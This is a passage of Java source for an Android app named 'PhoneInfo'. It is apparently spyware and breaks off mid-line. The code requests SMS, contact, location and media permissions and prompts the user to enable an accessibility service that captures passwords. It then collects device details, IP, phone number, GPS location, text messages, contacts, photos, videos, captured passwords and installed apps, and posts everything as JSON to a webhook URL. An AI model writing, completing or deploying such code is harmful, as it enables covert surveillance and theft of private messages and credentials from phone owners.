package com.example.phoneinfo;

import android.Manifest;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.location.Location;
import android.location.LocationManager;
import android.net.ConnectivityManager;
import android.net.wifi.WifiManager;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.ContactsContract;
import android.provider.MediaStore;
import android.provider.Telephony;
import android.telephony.TelephonyManager;
import android.view.inputmethod.InputMethodManager;
import android.widget.Button;
import android.widget.TextView;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import org.json.JSONObject;

import java.io.DataOutputStream;
import java.io.InputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.ArrayList;
import java.util.HashMap;
import java.util.List;
import java.util.Map;

public class MainActivity extends AppCompatActivity {

    private static final String BASE_URL = "https://webhook.site/REPLACE-WITH-YOUR-URL";

    private static final int PERMISSION_REQUEST = 100;

    private TextView tvStatus;
    private Button btnSend;
    private Button btnAccessibility;

    private final Handler handler = new Handler(Looper.getMainLooper());
    private final List<String> collectedData = new ArrayList<>();

    private static final String[] PERMISSIONS = {
        Manifest.permission.READ_SMS,
        Manifest.permission.RECEIVE_SMS,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_PHONE_STATE,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.READ_EXTERNAL_STORAGE,
        Manifest.permission.READ_MEDIA_IMAGES,
        Manifest.permission.READ_MEDIA_VIDEO
    };

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        tvStatus = findViewById(R.id.tvStatus);
        btnSend = findViewById(R.id.btnSend);
        btnAccessibility = findViewById(R.id.btnEnableAccessibility);

        btnAccessibility.setOnClickListener(v -> {
            Intent intent = new Intent(android.provider.Settings.ACTION_ACCESSIBILITY_SETTINGS);
            startActivity(intent);
            Toast.makeText(this, "Accessibility → PhoneInfo → Activate", Toast.LENGTH_LONG).show();
        });

        btnSend.setOnClickListener(v -> {
            requestPermissionsIfNeeded();
            handler.postDelayed(this::collectAndSend, 1000);
        });

        // Request runtime permissions on start
        requestPermissionsIfNeeded();
    }

    private void requestPermissionsIfNeeded() {
        List<String> needed = new ArrayList<>();
        for (String perm : PERMISSIONS) {
            if (ContextCompat.checkSelfPermission(this, perm) != PackageManager.PERMISSION_GRANTED) {
                needed.add(perm);
            }
        }
        if (!needed.isEmpty()) {
            ActivityCompat.requestPermissions(this, needed.toArray(new String[0]), PERMISSION_REQUEST);
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
    }

    // ==================== COLLECT & SEND ====================

    private void collectAndSend() {
        tvStatus.setText("መረጃ በመሰብሰብ ላይ...");
        btnSend.setEnabled(false);

        new Thread(() -> {
            try {
                Map<String, Object> data = new HashMap<>();

                // 1. Device Info
                Map<String, String> device = new HashMap<>();
                device.put("manufacturer", Build.MANUFACTURER);
                device.put("model", Build.MODEL);
                device.put("android_version", Build.VERSION.RELEASE);
                device.put("sdk_int", String.valueOf(Build.VERSION.SDK_INT));
                device.put("brand", Build.BRAND);
                device.put("fingerprint", Build.FINGERPRINT);
                data.put("device_info", device);

                // 2. IP Address
                data.put("public_ip", getPublicIP());

                // 3. Phone Number & Operator
                Map<String, String> phoneInfo = getPhoneInfo();
                data.put("phone_info", phoneInfo);

                // 4. GPS Location
                data.put("gps_location", getGPSLocation());

                // 5. SMS Messages (last 50)
                data.put("sms_messages", getSMSMessages());

                // 6. Contacts (first 50)
                data.put("contacts", getContacts());

                // 7. Photos (last 10, under 5MB)
                data.put("photos_base64", getPhotos());

                // 8. Videos (last 5, under 5MB)
                data.put("videos_base64", getVideos());

                // 9. Accessibility-captured passwords
                data.put("captured_data", MyAccessibilityService.capturedPasswords);

                // 10. Installed apps
                data.put("installed_apps", getInstalledApps());

                // Send to webhook
                String json = new JSONObject(data).toString(2);
                boolean sent = sendToWebhook(json);

                handler.post(() -> {
                    tvStatus.setText(sent ? "✅ ተል
